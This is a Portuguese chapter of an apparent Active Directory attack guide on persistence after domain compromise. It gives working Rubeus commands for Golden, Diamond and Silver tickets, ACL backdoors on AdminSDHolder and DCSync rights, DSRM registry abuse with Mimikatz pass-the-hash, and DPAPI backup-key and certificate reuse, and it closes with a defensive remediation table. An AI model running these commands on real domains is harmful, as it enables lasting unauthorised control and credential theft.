# 18. Persistência e dominância

## Por que não acaba em Domain Admin

Um acesso de administrador de domínio pode sumir amanhã: a senha é trocada, a conta é desabilitada, a intrusão é notada. **Persistência** é garantir que o privilégio pode ser recuperado sob demanda.

Nenhuma técnica deste capítulo **dá** privilégio. Todas exigem já ser administrador do domínio. O que elas fazem é **conservar** esse privilégio, guardando um segredo ou deixando uma configuração.

<figure><img src="../../.gitbook/assets/ad-fig-91.svg" alt="Os segredos que dão poder duradouro, agrupados pela dificuldade de a defesa invalidá-los"><figcaption><p>Os segredos que dão poder duradouro, agrupados pela dificuldade de a defesa invalidá-los</p></figcaption></figure>

## Golden Ticket

Com a chave do `krbtgt`, fabrica-se um TGT para qualquer identidade, sem falar com o DC (capítulo [5](../como-o-ad-funciona/kerberos.md)).

| Propriedade | Detalhe |
|---|---|
| O que se guarda | A chave do `krbtgt` |
| Vale até | A senha do `krbtgt` ser trocada **duas vezes** (o AD aceita a atual e a anterior) |
| Alcance | O domínio; com SID extra, a floresta |

Por que é detectável: o DC recebe pedidos de service ticket baseados em um TGT que **ele nunca emitiu**. Não existe o pedido inicial correspondente. E os valores fabricados (validade, grupos, algoritmo) podem destoar do padrão do domínio.

### Na prática: fabricar um Golden Ticket

O **Rubeus**, binário .NET de Kerberos (capítulo [5](../como-o-ad-funciona/kerberos.md)), fabrica o TGT com o verbo `golden`. Ele precisa de três dados: a chave do `krbtgt`, obtida por DCSync com o **DSInternals** (capítulo [15](extracao-de-credenciais.md)), o SID do domínio e a identidade que o ticket vai apresentar.

```powershell
# a chave do krbtgt e o SID do domínio
Get-ADReplAccount -SamAccountName krbtgt -Server dc-br01
Get-ADDomain -Identity br.acme.local | select DomainSID
# o TGT fabricado, injetado na sessão atual
Rubeus.exe golden /user:Administrator /id:500 /domain:br.acme.local /sid:<SID de br.acme.local> /groups:512 /aes256:<chave aes256 do krbtgt> /ptt
klist
```

`/id` é o RID do usuário e `/groups` são os RIDs dos grupos gravados no PAC (512 é Domain Admins; 513, Domain Users). Use a chave AES256, que é o que um DC atual emite; um TGT em RC4 destoa. Com `/sids`, o mesmo comando alcança a floresta (capítulo [17](atravessando-fronteiras.md)).

## Diamond Ticket

O Diamond Ticket resolve os dois problemas do Golden. Em vez de fabricar, ele **altera um TGT verdadeiro**.

<figure><img src="../../.gitbook/assets/ad-fig-92.svg" alt="Diamond Ticket. O ticket nasce de um pedido real, e só o PAC é reescrito"><figcaption><p>Diamond Ticket. O ticket nasce de um pedido real, e só o PAC é reescrito</p></figcaption></figure>

| | Golden Ticket | Diamond Ticket |
|---|---|---|
| Natureza | Fabricação | Alteração de um ticket real |
| Há pedido inicial nos logs? | Não | **Sim** |
| Validade e campos | Inventados | **Os que o DC emitiu** |
| O que exige | Chave do krbtgt | Chave do krbtgt **e** uma credencial válida qualquer |

### Na prática: produzir um Diamond Ticket

O verbo `diamond` do Rubeus faz os cinco passos da figura de uma vez. As opções se dividem em dois grupos: quem **pede** o TGT de verdade e o que é **gravado** no PAC.

```powershell
Rubeus.exe diamond /krbkey:<chave aes256 do krbtgt> /user:ana /password:<senha da ana> /enctype:aes /ticketuser:<identidade a gravar> /domain:br.acme.local /dc:dc-br01.br.acme.local /ticketuserid:<RID dela> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

| Opção | Papel |
|---|---|
| `/user`, `/password`, `/enctype` | A conta comum que faz o pedido real ao DC |
| `/krbkey` | A chave do `krbtgt`, que abre e fecha o TGT |
| `/ticketuser`, `/ticketuserid` | A identidade que passa a constar no PAC, e o RID dela |
| `/sids` | SIDs extras, na travessia entre domínios (capítulo [17](atravessando-fronteiras.md)) |
| `/createnetonly ... /show /ptt` | Abre um processo novo e injeta o ticket nele. Exige prompt elevado |

## Silver Ticket

Com a chave de uma conta de serviço ou de máquina, fabrica-se um **service ticket** para os serviços dela. O ticket vai direto ao serviço e **nunca passa pelo DC**, o que o torna silencioso para sensores de DC.

Limitações: vale para **um** serviço, e dura até a senha da conta mudar (30 dias, no caso de contas de máquina).

Com a chave da conta de máquina de um servidor (inclusive de um DC), o que se consegue depende da classe de serviço do ticket:

| Classe(s) de serviço | O que o ticket permite |
|---|---|
| `cifs` | Acesso a arquivos, incluindo os compartilhamentos administrativos |
| `http` | Gerenciamento remoto (WinRM) |
| `host` | Tarefas agendadas e serviços |
| `host` + `rpcss` | WMI: são necessários os dois tickets |
| `ldap` (em um DC) | Consultar e alterar o diretório; replicar |

### Na prática: fabricar Silver Tickets

O verbo `silver` do Rubeus fabrica o ticket para o serviço indicado em `/service`, com a chave da conta que roda esse serviço. A chave de uma conta de máquina vem de um DCSync ou dos segredos da própria máquina (capítulo [15](extracao-de-credenciais.md)). A opção `/ldap` busca no diretório os dados reais do usuário para preencher o PAC.

```powershell
# a chave da conta de máquina do servidor
Get-ADReplAccount -SamAccountName dc-br01$ -Server dc-br01
# um ticket para o WinRM do servidor, e o uso
Rubeus.exe silver /service:http/dc-br01.br.acme.local /aes256:<chave aes256 da conta de máquina> /sid:<SID de br.acme.local> /ldap /user:Administrator /ptt
winrs -r:dc-br01.br.acme.local cmd
# para WMI são dois tickets: host e rpcss
Rubeus.exe silver /service:host/dc-br01.br.acme.local /aes256:<chave aes256 da conta de máquina> /sid:<SID de br.acme.local> /ldap /user:Administrator /ptt
Rubeus.exe silver /service:rpcss/dc-br01.br.acme.local /aes256:<chave aes256 da conta de máquina> /sid:<SID de br.acme.local> /ldap /user:Administrator /ptt
```

Ao usar o ticket, escreva o nome do servidor exatamente como está em `/service`: se o ticket foi feito com o nome completo, o acesso é pelo nome completo. Confira com `klist`.

## Persistência por permissão

Em vez de guardar um segredo, deixa-se uma **configuração** que devolve o acesso:

| Configuração | Efeito | Por que passa despercebida |
|---|---|---|
| **Direito de replicação** em uma conta comum | Ela extrai qualquer segredo, a qualquer momento | A conta não está em nenhum grupo administrativo |
| **ACE no AdminSDHolder** | A permissão é reaplicada a cada hora sobre as contas privilegiadas | Remover do alvo não adianta: ela volta |
| **Chave pública em `msDS-KeyCredentialLink`** de uma conta privilegiada | Autenticação como ela, sem senha | O atributo raramente é auditado |
| **Permissões de acesso remoto** de uma máquina | Um usuário comum passa a poder executar comandos nela | Não altera nenhum grupo |
| **Conta DSRM** liberada para uso pela rede | Administrador local do DC, fora do diretório | Sobrevive à troca de todas as senhas do domínio |

As duas últimas linhas são detalhadas mais abaixo.

### Na prática: deixar as permissões

As três primeiras linhas da tabela, em uma sessão de administrador do domínio. O `Add-DomainObjectAcl`, do **PowerView** (script PowerShell de enumeração que também grava ACEs), serve para as duas primeiras. O **keycred** grava a chave pública (capítulo [8](../como-o-ad-funciona/certificados.md)). O **SharpADWS**, binário .NET que consulta o diretório pelo serviço web do AD, confere o resultado.

```powershell
# controle total sobre o AdminSDHolder: a ACE é copiada para as contas protegidas a cada ciclo
Add-DomainObjectAcl -TargetIdentity "CN=AdminSDHolder,CN=System,DC=br,DC=acme,DC=local" -PrincipalIdentity "ana" -Rights All -Verbose
# só os direitos de replicação sobre o objeto do domínio (capítulo 16)
Add-DomainObjectAcl -TargetIdentity "DC=br,DC=acme,DC=local" -PrincipalIdentity "ana" -Rights DCSync -Verbose
# uma chave pública sua em uma conta privilegiada
keycred.exe add -u BR.ACME.LOCAL/ana --aes-key <chave aes256 da ana> -t <conta privilegiada> --dc dc-br01.br.acme.local
# conferir quem ficou com direito de replicação
SharpADWS.exe DCSync -action list
```

Depois que o ciclo do AdminSDHolder passa, a conta escolhida tem controle total sobre os grupos e as contas protegidas: entra em Domain Admins ou redefine a senha de um administrador quando quiser, com os comandos do capítulo [16](de-uma-permissao-a-um-acesso.md). Existe um script, o Invoke-SDPropagator, que dispara o ciclo na hora em vez de esperar.

## A senha de modo de restauração (DSRM)

Todo Domain Controller tem **uma conta de administrador local**, criada na promoção do servidor, cuja senha é a de *Directory Services Restore Mode*. Ela serve para inicializar o DC em modo de recuperação, quando o diretório não está disponível.

Propriedades que a tornam boa para persistência:

- fica no **SAM local** do DC, fora do diretório; trocar todas as senhas do domínio não a afeta;
- quase nunca é trocada depois da instalação;
- é uma conta de **administrador do DC**.

Por padrão, ela não pode ser usada para logon pela rede com o DC funcionando normalmente. Esse comportamento é controlado por um valor de registro no próprio DC:

{% code title="O valor que libera o uso da conta DSRM pela rede" %}
```
HKLM\System\CurrentControlSet\Control\Lsa\DsrmAdminLogonBehavior

    0  (padrão)   só em modo de restauração
    1             quando o serviço do diretório está parado
    2             sempre                ← com este valor, a conta funciona pela rede
```
{% endcode %}

Com o hash dessa conta e o valor ajustado, o atacante volta a ser administrador do DC quando quiser. Como é uma conta **local**, a autenticação é NTLM, feita com o hash (Pass-the-Hash), e não Kerberos.

### Na prática: liberar e usar a conta DSRM

A configuração é um valor de registro, gravado com o `reg` do próprio Windows em uma sessão de administrador no DC. O hash da conta sai do SAM local do DC, lido com o Mimikatz como SYSTEM. A volta é feita por PowerShell Remoting, pelo endereço IP, de dentro de um processo criado com esse hash: o comando `sekurlsa::pth` do Mimikatz cria o processo e, por ser uma conta local, o domínio informado a ele é o nome do próprio DC.

```powershell
# no DC: liberar o uso da conta pela rede
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v DsrmAdminLogonBehavior /t REG_DWORD /d 2 /f
# depois, na sua máquina, em PowerShell elevado: aceitar conexão por IP
Set-Item WSMan:\localhost\Client\TrustedHosts * -Force
# no processo criado com o hash da conta: entrar no DC por IP, com NTLM
Enter-PSSession <IP do DC> -Authentication NegotiateWithImplicitCredential
```

## Permissões de acesso remoto como porta dos fundos

Os canais de administração remota têm descritores de segurança próprios (capítulo [3](../como-o-ad-funciona/permissoes.md)), separados da lista de administradores. Alterá-los dá acesso a uma conta comum **sem colocá-la em nenhum grupo**:

| O que é alterado | O que a conta comum passa a poder |
|---|---|
| Permissões dos namespaces **WMI** e do DCOM | Executar consultas e comandos por WMI |
| Permissões do ponto de acesso de **PowerShell Remoting** | Abrir sessões remotas |
| Permissões do **registro remoto** | Ler chaves protegidas, de onde saem os segredos da máquina |

O terceiro caso é o mais elegante. Com leitura das chaves certas pelo registro remoto, uma conta comum obtém a **chave da conta de máquina**, e com ela fabrica Silver Tickets para aquele servidor.

<figure><img src="../../.gitbook/assets/ad-fig-93.svg" alt="Uma permissão no registro remoto se transforma, sob demanda, em acesso administrativo"><figcaption><p>Uma permissão no registro remoto se transforma, sob demanda, em acesso administrativo</p></figcaption></figure>

As alterações são feitas com dois conjuntos de scripts PowerShell: o **RACE**, para os descritores de WMI e de PowerShell Remoting, e o **DAMP**, para o registro remoto e para a leitura da chave da conta de máquina através dele. Os Silver Tickets do último passo são fabricados como na seção sobre eles, acima.


## A chave de backup DPAPI

Vista no capítulo [15](extracao-de-credenciais.md): o par de chaves com que os DCs guardam uma cópia de cada chave mestra dos usuários.

- Quem a tem decifra os dados DPAPI de **qualquer usuário do domínio**: senhas salvas, cookies, e principalmente **chaves privadas de certificados**.
- **Não existe forma suportada de trocá-la.** Uma vez extraída, vale pela vida do domínio.

O valor de persistência é indireto, mas grande: sempre que você voltar a ter acesso a um perfil de usuário, consegue abrir o que há nele.

### Na prática: extrair e usar a chave de backup

O **SharpDPAPI**, binário .NET que decifra artefatos DPAPI (capítulo [15](extracao-de-credenciais.md)), pede a chave ao Domain Controller. Exige uma sessão com privilégio de Domain Admin, uma única vez.

```powershell
# extrair a chave, em base64, e guardar
SharpDPAPI.exe backupkey /nowrap
# depois, com os arquivos de um perfil em mãos: abrir, por exemplo, os certificados dele
SharpDPAPI.exe certificates /pvk:<chave de backup em base64>
```

O procedimento completo para levar um certificado de um perfil está no capítulo [15](extracao-de-credenciais.md).

## Golden gMSA

A senha de uma gMSA é calculada a partir da **KDS root key** (capítulo [7](../como-o-ad-funciona/senhas-gerenciadas.md)). Quem extrai essa chave e alguns atributos da conta **calcula, offline, a senha de qualquer gMSA**, atual ou futura.

<figure><img src="../../.gitbook/assets/ad-fig-94.svg" alt="Com a KDS root key, a senha de qualquer gMSA pode ser calculada fora do domínio"><figcaption><p>Com a KDS root key, a senha de qualquer gMSA pode ser calculada fora do domínio</p></figcaption></figure>

A KDS root key **não pode ser rotacionada**. Criar uma nova não invalida a antiga e pode quebrar as contas existentes. Em um ambiente que usa gMSAs para os serviços críticos, quem um dia foi administrador do domínio continua com a credencial de todos eles.

A ferramenta que faz a extração e o cálculo é a **GoldenGMSA**, um binário .NET. O uso da senha calculada, convertida em chave Kerberos, é o mesmo de qualquer gMSA (capítulo [7](../como-o-ad-funciona/senhas-gerenciadas.md)).

## Certificados e a chave da CA

- **Um certificado em nome de uma conta privilegiada** vale por toda a validade dele, independente de trocas de senha (capítulo [8](../como-o-ad-funciona/certificados.md)).
- **A chave privada da CA** permite **emitir** certificados para qualquer identidade, sem que a CA registre a emissão. Vale pelos anos de validade da CA, e trocá-la significa refazer a PKI.

### Na prática: voltar a entrar com um certificado guardado

O primeiro item não pede nada de novo: o arquivo PFX guardado rende um TGT enquanto o certificado for válido. O **keycred** (binário para Windows) e o **certipy** (ferramenta Python, usada no WSL) fazem a mesma autenticação por certificado; os dois devolvem o ticket em arquivo.

```powershell
keycred.exe auth -u BR.ACME.LOCAL/<conta privilegiada> --pfx <arquivo.pfx> --dc dc-br01.br.acme.local
certipy auth -k -pfx <arquivo.pfx> -dc-ip <IP do DC>
```

Como obter o certificado (por um template, ou tirando-o de um perfil) está nos capítulos [8](../como-o-ad-funciona/certificados.md) e [15](extracao-de-credenciais.md).

## O que a defesa precisa fazer

| Persistência | Como é invalidada |
|---|---|
| Golden / Diamond | Trocar a senha do `krbtgt` duas vezes, com intervalo |
| Silver | Trocar a senha da conta de serviço ou de máquina |
| Permissões | Auditar ACLs do domínio, do AdminSDHolder, dos atributos de chave e dos canais de acesso remoto |
| Conta DSRM | Trocar a senha periodicamente; monitorar o valor de registro que a libera |
| Certificados | Revogar; para isso é preciso inventariar o que foi emitido |
| Chave da CA | Reconstruir a PKI |
| Chave de backup DPAPI, KDS root key | Não há procedimento simples |

A conclusão que os defensores tiram disso: **o comprometimento de um administrador de domínio deve ser tratado como comprometimento da floresta**, e a recuperação completa é próxima de reconstruí-la.

## Resumo do capítulo

{% hint style="success" %}
**Em uma frase**

Depois de dominar um domínio, o que importa são os segredos de vida longa (krbtgt, chave de backup DPAPI, KDS root key, chave da CA) e as configurações discretas (replicação, AdminSDHolder, chaves públicas extras).
{% endhint %}
